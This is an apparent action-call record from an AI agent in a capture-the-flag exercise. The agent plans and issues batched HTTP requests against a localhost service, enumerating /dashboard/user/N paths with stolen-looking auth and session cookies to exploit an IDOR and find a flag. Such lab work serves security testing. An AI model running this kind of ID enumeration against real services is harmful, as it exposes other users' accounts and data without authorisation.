# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 遍历/dashboard/user/N路径尝试IDOR获取flag

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s, 若无flag则尝试query参数或更大范围","directly_call_tool_name":"batch_do_http_request","directly_call_tool_params":{"base-url":"http://127.0.0.1:32791","concurrent":10,"headers":"Cookie: auth_token=eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VybmFtZSI6InRlc3QiLCJ1c2VyX2lkIjoxMDAzMiwidXNlcl90eXBlIjoiY3VzdG9tZXIifQ.ubKxvL3U9FouYhgqbsNNfV7C6iaVCJ83foZ1bq8roEs; session=eyJ1c2VyX2lkIjoxMDAzMn0.ahf2yA.EZlmhpFJjws8Ub9CZlaF9sbmxIs","keyword":"flag","method":"GET","redirect-times":0,"timeout":10},"human_readable_thought":"遍历/dashboard/user/N路径尝试IDOR获取flag","identifier":"enum_dashboard_user_id_path","next_movements":[{"id":"wider_id_enum_dashboard","op":"doing"}]}
```

